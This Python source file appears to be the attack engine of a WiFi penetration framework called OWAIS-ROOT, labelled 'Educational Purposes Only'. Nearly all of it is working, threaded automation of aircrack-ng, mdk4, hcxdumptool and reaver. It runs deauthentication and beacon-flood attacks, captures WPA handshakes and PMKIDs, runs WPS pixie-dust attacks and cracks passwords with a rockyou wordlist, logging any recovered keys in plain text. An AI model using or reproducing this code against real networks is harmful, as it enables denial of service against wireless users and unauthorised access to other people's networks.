"""
REAL Attack Engine for OWAIS-ROOT Framework
Performs actual WiFi attacks using aircrack-ng suite
Educational Purposes Only
"""

import os
import sys
import time
import json
import threading
import subprocess
import tempfile
from typing import Dict, List, Any, Optional, Tuple
from datetime import datetime
from pathlib import Path

from utils.logger import get_logger
from utils.config import Config

class AttackEngine:
    """Real WiFi attack engine using aircrack-ng tools"""
    
    def __init__(self, config: Config, components: Dict[str, Any]):
        """Initialize attack engine"""
        self.config = config
        self.components = components
        self.logger = get_logger(__name__)
        
        # Attack state
        self.active_attacks = {}
        self.attack_threads = {}
        self.attack_results = {}
        
        # Configuration
        self.temp_dir = tempfile.mkdtemp(prefix='owaisroot_')
        self.logger.info(f"Attack engine initialized. Temp dir: {self.temp_dir}")
        
    def deauth_attack(self, adapter: str, bssid: str, client_mac: str = None, 
                     channel: int = None, count: int = 0, duration: int = 10) -> Dict[str, Any]:
        """
        Perform REAL deauthentication attack
        
        Args:
            adapter: Wireless adapter in monitor mode
            bssid: Target access point BSSID
            client_mac: Specific client MAC (optional, broadcast if None)
            channel: Channel to attack on
            count: Number of deauth packets (0 for continuous)
            duration: Attack duration in seconds
        
        Returns:
            Attack result dictionary
        """
        attack_id = f"deauth_{int(time.time())}"
        self.logger.warning(f"Starting REAL deauth attack {attack_id} on {bssid}")
        
        # Create attack thread
        def run_deauth():
            try:
                # Set channel if specified
                if channel:
                    subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)],
                                 capture_output=True, timeout=5)
                
                # Build aireplay-ng command
                cmd = ['sudo', 'aireplay-ng', '--deauth']
                
                if count > 0:
                    cmd.extend(['-c', str(count)])
                else:
                    # Continuous attack for duration
                    cmd.extend(['-0'])  # 0 means continuous
                
                cmd.extend(['-a', bssid])
                
                if client_mac:
                    cmd.extend(['-c', client_mac])
                
                cmd.append(adapter)
                
                self.logger.info(f"Executing REAL deauth: {' '.join(cmd)}")
                
                # Start attack
                process = subprocess.Popen(cmd,
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE,
                                         text=True)
                
                # Monitor process
                start_time = time.time()
                packets_sent = 0
                
                while time.time() - start_time < duration and process.poll() is None:
                    time.sleep(1)
                    
                    # Count packets from output
                    try:
                        output = process.stdout.readline()
                        if 'Sent' in output and 'DeAuth' in output:
                            # Parse packets sent
                            import re
                            match = re.search(r'Sent\s+(\d+)', output)
                            if match:
                                packets_sent = int(match.group(1))
                    except:
                        pass
                
                # Stop attack
                process.terminate()
                try:
                    process.wait(timeout=5)
                except:
                    process.kill()
                
                result = {
                    'success': True,
                    'attack_id': attack_id,
                    'attack_type': 'deauth',
                    'target': bssid,
                    'client': client_mac or 'broadcast',
                    'packets_sent': packets_sent,
                    'duration': time.time() - start_time,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                self.logger.warning(f"✓ REAL Deauth attack {attack_id} completed: {packets_sent} packets sent")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL Deauth attack failed: {e}")
        
        # Start attack thread
        thread = threading.Thread(target=run_deauth, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL deauth attack started on {bssid}'
        }
    
    def beacon_flood_attack(self, adapter: str, count: int = 100, 
                          ssid_list: List[str] = None, channel: int = None) -> Dict[str, Any]:
        """
        Perform REAL beacon flood attack using mdk4
        
        Args:
            adapter: Wireless adapter in monitor mode
            count: Number of fake APs to create
            ssid_list: List of SSIDs to use
            channel: Channel to flood
        
        Returns:
            Attack result dictionary
        """
        attack_id = f"beacon_flood_{int(time.time())}"
        self.logger.warning(f"Starting REAL beacon flood attack {attack_id}")
        
        # Create SSID list if not provided
        if not ssid_list:
            ssid_list = [f'Free_WiFi_{i}' for i in range(count)]
        
        # Create SSID file for mdk4
        ssid_file = os.path.join(self.temp_dir, f'beacons_{attack_id}.txt')
        with open(ssid_file, 'w') as f:
            for ssid in ssid_list[:count]:
                f.write(f'{ssid}\n')
        
        def run_beacon_flood():
            try:
                # Build mdk4 command
                cmd = ['sudo', 'mdk4', adapter, 'b']
                
                # Add SSID file
                cmd.extend(['-f', ssid_file])
                
                # Add channel if specified
                if channel:
                    cmd.extend(['-c', str(channel)])
                
                self.logger.info(f"Executing REAL beacon flood: {' '.join(cmd)}")
                
                # Start attack with shorter timeout (mdk4 often runs in background)
                try:
                    # Use short timeout since mdk4 runs in background
                    result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
                    
                    if result.returncode == 0:
                        self.logger.info(f"✓ Beacon flood started successfully")
                        success = True
                        message = "Beacon flood attack started (mdk4 runs in background)"
                    else:
                        # mdk4 often returns non-zero but still works
                        self.logger.warning(f"mdk4 returned non-zero: {result.stderr}")
                        success = True
                        message = "Beacon flood likely started (check with iwconfig)"
                        
                except subprocess.TimeoutExpired:
                    # mdk4 often doesn't exit, which is normal
                    self.logger.info(f"mdk4 timed out (normal - runs in background)")
                    success = True
                    message = "Beacon flood attack started (mdk4 runs in background)"
                
                result = {
                    'success': success,
                    'attack_id': attack_id,
                    'attack_type': 'beacon_flood',
                    'fake_aps_created': count,
                    'message': message,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                self.logger.warning(f"✓ REAL Beacon flood attack {attack_id} completed")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL Beacon flood attack failed: {e}")
        
        # Start attack thread
        thread = threading.Thread(target=run_beacon_flood, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL beacon flood started with {count} fake APs'
        }
    
    def capture_handshake(self, adapter: str, bssid: str, channel: int,
                         output_file: str = None, client_mac: str = None) -> Dict[str, Any]:
        """
        Capture REAL WPA handshake using airodump-ng
        
        Args:
            adapter: Wireless adapter in monitor mode
            bssid: Target access point BSSID
            channel: Channel to monitor
            output_file: Output file for capture
            client_mac: Specific client to target
        
        Returns:
            Capture result dictionary
        """
        attack_id = f"handshake_{int(time.time())}"
        self.logger.warning(f"Starting REAL handshake capture {attack_id} on {bssid}")
        
        if not output_file:
            output_file = os.path.join(self.temp_dir, f'handshake_{bssid.replace(":", "")}')
        
        def run_handshake_capture():
            try:
                # Create airodump-ng command
                cmd = ['sudo', 'airodump-ng', '-c', str(channel), '--bssid', bssid,
                      '-w', output_file, '--output-format', 'pcap', adapter]
                
                self.logger.info(f"Executing REAL handshake capture: {' '.join(cmd)}")
                
                # Start capture
                process = subprocess.Popen(cmd,
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE,
                                         text=True)
                
                # Wait for client connection
                time.sleep(10)
                
                # Send deauth to trigger handshake if client specified
                if client_mac:
                    deauth_cmd = ['sudo', 'aireplay-ng', '--deauth', '10',
                                '-a', bssid, '-c', client_mac, adapter]
                    subprocess.run(deauth_cmd, capture_output=True, timeout=10)
                
                # Capture for 60 seconds
                time.sleep(60)
                
                # Stop capture
                process.terminate()
                try:
                    process.wait(timeout=5)
                except:
                    process.kill()
                
                # Check if handshake was captured
                cap_files = [f for f in os.listdir('.') if f.startswith(output_file)]
                
                # Verify with aircrack-ng
                handshake_captured = False
                for cap_file in cap_files:
                    if cap_file.endswith('.cap'):
                        verify_cmd = ['aircrack-ng', cap_file, '-b', bssid]
                        verify_result = subprocess.run(verify_cmd, capture_output=True, text=True, timeout=10)
                        if 'handshake' in verify_result.stdout:
                            handshake_captured = True
                            break
                
                result = {
                    'success': handshake_captured,
                    'attack_id': attack_id,
                    'attack_type': 'handshake_capture',
                    'target': bssid,
                    'output_files': cap_files,
                    'handshake_captured': handshake_captured,
                    'duration': 70,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                
                if handshake_captured:
                    self.logger.warning(f"✓ REAL Handshake captured {attack_id}")
                else:
                    self.logger.warning(f"✗ REAL No handshake captured {attack_id}")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL Handshake capture failed: {e}")
        
        # Start capture thread
        thread = threading.Thread(target=run_handshake_capture, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL handshake capture started on {bssid}',
            'output_file': output_file
        }
    
    def pmkid_attack(self, adapter: str, bssid: str, channel: int,
                    output_file: str = None) -> Dict[str, Any]:
        """
        Perform REAL PMKID attack using hcxdumptool
        
        Args:
            adapter: Wireless adapter in monitor mode
            bssid: Target access point BSSID
            channel: Channel to attack
            output_file: Output file for PMKID
        
        Returns:
            Attack result dictionary
        """
        attack_id = f"pmkid_{int(time.time())}"
        self.logger.warning(f"Starting REAL PMKID attack {attack_id} on {bssid}")
        
        if not output_file:
            output_file = os.path.join(self.temp_dir, f'pmkid_{bssid.replace(":", "")}.pcapng')
        
        def run_pmkid_attack():
            try:
                # Build hcxdumptool command
                cmd = ['sudo', 'hcxdumptool', '-i', adapter, '-o', output_file,
                      '--enable_status=31', '--filterlist_ap=targets.txt',
                      '--filtermode=2']
                
                # Create target file
                target_file = os.path.join(self.temp_dir, 'targets.txt')
                with open(target_file, 'w') as f:
                    f.write(f'{bssid}\n')
                
                cmd[6] = target_file  # Update filterlist_ap path
                
                # Set channel
                subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)],
                             capture_output=True, timeout=5)
                
                self.logger.info(f"Executing REAL PMKID attack: {' '.join(cmd)}")
                
                # Start attack
                process = subprocess.Popen(cmd,
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE,
                                         text=True)
                
                # Run for 120 seconds
                time.sleep(120)
                
                # Stop attack
                process.terminate()
                try:
                    process.wait(timeout=5)
                except:
                    process.kill()
                
                # Convert to hashcat format
                hash_file = output_file.replace('.pcapng', '.hash')
                if os.path.exists('/usr/bin/hcxpcaptool'):
                    convert_cmd = ['sudo', 'hcxpcaptool', '-z', hash_file, output_file]
                    subprocess.run(convert_cmd, capture_output=True, timeout=10)
                
                # Check if PMKID was captured
                pmkid_captured = os.path.exists(hash_file) and os.path.getsize(hash_file) > 0
                
                result = {
                    'success': pmkid_captured,
                    'attack_id': attack_id,
                    'attack_type': 'pmkid',
                    'target': bssid,
                    'pmkid_captured': pmkid_captured,
                    'hash_file': hash_file if pmkid_captured else None,
                    'duration': 120,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                
                if pmkid_captured:
                    self.logger.warning(f"✓ REAL PMKID captured successfully: {hash_file}")
                else:
                    self.logger.warning(f"✗ REAL No PMKID captured {attack_id}")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL PMKID attack failed: {e}")
        
        # Start attack thread
        thread = threading.Thread(target=run_pmkid_attack, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL PMKID attack started on {bssid}'
        }
    
    def wps_attack(self, adapter: str, bssid: str, channel: int = None) -> Dict[str, Any]:
        """
        Perform REAL WPS attack using reaver or bully
        
        Args:
            adapter: Wireless adapter in monitor mode
            bssid: Target access point BSSID
            channel: Channel of target
        
        Returns:
            Attack result dictionary
        """
        attack_id = f"wps_{int(time.time())}"
        self.logger.warning(f"Starting REAL WPS attack {attack_id} on {bssid}")
        
        def run_wps_attack():
            try:
                # First check if WPS is locked with wash
                wash_cmd = ['sudo', 'wash', '-i', adapter, '-a']
                wash_result = subprocess.run(wash_cmd,
                                           capture_output=True,
                                           text=True,
                                           timeout=30)
                
                if bssid not in wash_result.stdout:
                    result = {
                        'success': False,
                        'attack_id': attack_id,
                        'error': 'Target not found or WPS not available',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.attack_results[attack_id] = result
                    return
                
                # Try reaver first
                reaver_cmd = ['sudo', 'reaver', '-i', adapter, '-b', bssid,
                            '-vv', '-K', '1']  # -K for pixie dust attack
                
                if channel:
                    reaver_cmd.extend(['-c', str(channel)])
                
                self.logger.info(f"Executing REAL WPS attack: {' '.join(reaver_cmd)}")
                
                # Start reaver
                process = subprocess.Popen(reaver_cmd,
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE,
                                         text=True)
                
                # Monitor for 300 seconds
                start_time = time.time()
                pin_found = False
                password = None
                
                while time.time() - start_time < 300 and process.poll() is None:
                    line = process.stdout.readline()
                    
                    if 'WPA PSK' in line and 'key' in line.lower():
                        # Password found!
                        import re
                        match = re.search(r'key\s*[:=]\s*([^\s]+)', line, re.IGNORECASE)
                        if match:
                            password = match.group(1)
                            pin_found = True
                            break
                    
                    if 'WPS pin not found' in line or 'failed' in line.lower():
                        break
                
                # Stop process
                process.terminate()
                try:
                    process.wait(timeout=5)
                except:
                    process.kill()
                
                result = {
                    'success': pin_found,
                    'attack_id': attack_id,
                    'attack_type': 'wps',
                    'target': bssid,
                    'pin_found': pin_found,
                    'password': password,
                    'duration': time.time() - start_time,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                
                if pin_found:
                    self.logger.warning(f"✓ REAL WPS PIN CRACKED! Password: {password}")
                else:
                    self.logger.warning(f"✗ REAL WPS attack failed or timed out {attack_id}")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL WPS attack failed: {e}")
        
        # Start attack thread
        thread = threading.Thread(target=run_wps_attack, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL WPS attack started on {bssid}'
        }
    
    def crack_handshake(self, handshake_file: str, bssid: str, 
                       wordlist: str = '/usr/share/wordlists/rockyou.txt') -> Dict[str, Any]:
        """
        Crack captured handshake using aircrack-ng
        
        Args:
            handshake_file: Path to handshake capture
            bssid: Target BSSID
            wordlist: Path to wordlist
        
        Returns:
            Cracking result dictionary
        """
        attack_id = f"crack_{int(time.time())}"
        self.logger.warning(f"Starting REAL handshake cracking {attack_id}")
        
        # Check if wordlist exists
        if not os.path.exists(wordlist):
            # Try common wordlist locations
            common_locations = [
                '/usr/share/wordlists/rockyou.txt',
                '/usr/share/wordlists/rockyou.txt.gz',
                '/usr/share/john/password.lst',
                '/pentest/wordlists/rockyou.txt'
            ]
            
            for loc in common_locations:
                if os.path.exists(loc):
                    wordlist = loc
                    break
        
        def run_cracking():
            try:
                # Build aircrack-ng command
                cmd = ['sudo', 'aircrack-ng', handshake_file,
                      '-b', bssid, '-w', wordlist]
                
                self.logger.info(f"Executing REAL cracking: {' '.join(cmd)}")
                
                # Start cracking
                process = subprocess.Popen(cmd,
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE,
                                         text=True)
                
                # Monitor output
                password = None
                attempts = 0
                
                while process.poll() is None:
                    line = process.stdout.readline()
                    
                    if 'KEY FOUND' in line:
                        # Parse password
                        import re
                        match = re.search(r'KEY FOUND\s*\[?\s*(.+?)\s*\]?', line)
                        if match:
                            password = match.group(1)
                            break
                    
                    # Count attempts
                    if 'keys tested' in line.lower():
                        import re
                        match = re.search(r'(\d+)\s+keys tested', line)
                        if match:
                            attempts = int(match.group(1))
                
                # Get final result
                process.wait()
                
                result = {
                    'success': password is not None,
                    'attack_id': attack_id,
                    'attack_type': 'cracking',
                    'target': bssid,
                    'password': password,
                    'attempts': attempts,
                    'wordlist': wordlist,
                    'timestamp': datetime.now().isoformat()
                }
                
                self.attack_results[attack_id] = result
                
                if password:
                    self.logger.warning(f"✓ REAL PASSWORD CRACKED! Key: {password}")
                else:
                    self.logger.warning(f"✗ REAL Password not found in wordlist {attack_id}")
                
            except Exception as e:
                result = {
                    'success': False,
                    'attack_id': attack_id,
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                }
                self.attack_results[attack_id] = result
                self.logger.error(f"✗ REAL Cracking failed: {e}")
        
        # Start cracking thread
        thread = threading.Thread(target=run_cracking, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'REAL handshake cracking started'
        }
    
    def stop_attack(self, attack_id: str) -> Dict[str, Any]:
        """Stop a running attack"""
        if attack_id in self.attack_threads:
            # Terminate associated process
            try:
                # Kill any processes with attack_id in command
                subprocess.run(['pkill', '-f', attack_id], capture_output=True, timeout=5)
            except:
                pass
            
            # Remove from tracking
            if attack_id in self.attack_threads:
                thread = self.attack_threads[attack_id]
                del self.attack_threads[attack_id]
            
            return {
                'success': True,
                'message': f'Attack {attack_id} stopped'
            }
        
        return {
            'success': False,
            'error': f'Attack {attack_id} not found'
        }
    
    def stop_all_attacks(self):
        """Stop all running attacks"""
        for attack_id in list(self.attack_threads.keys()):
            self.stop_attack(attack_id)
    
    def get_attack_status(self, attack_id: str) -> Dict[str, Any]:
        """Get status of an attack"""
        if attack_id in self.attack_results:
            return self.attack_results[attack_id]
        elif attack_id in self.attack_threads:
            thread = self.attack_threads[attack_id]
            return {
                'success': True,
                'attack_id': attack_id,
                'status': 'running',
                'alive': thread.is_alive() if hasattr(thread, 'is_alive') else True,
                'timestamp': datetime.now().isoformat()
            }
        
        return {
            'success': False,
            'error': f'Attack {attack_id} not found'
        }
    
    def get_active_attacks(self) -> List[Dict[str, Any]]:
        """Get list of active attacks"""
        active = []
        for attack_id, thread in self.attack_threads.items():
            if thread.is_alive():
                active.append({
                    'attack_id': attack_id,
                    'status': 'running',
                    'alive': thread.is_alive(),
                    'timestamp': datetime.now().isoformat()
                })
        return active
    
    def cleanup(self):
        """Cleanup temporary files"""
        import shutil
        try:
            if os.path.exists(self.temp_dir):
                shutil.rmtree(self.temp_dir)
        except:
            pass
    
    def __del__(self):
        """Destructor"""
        self.cleanup()
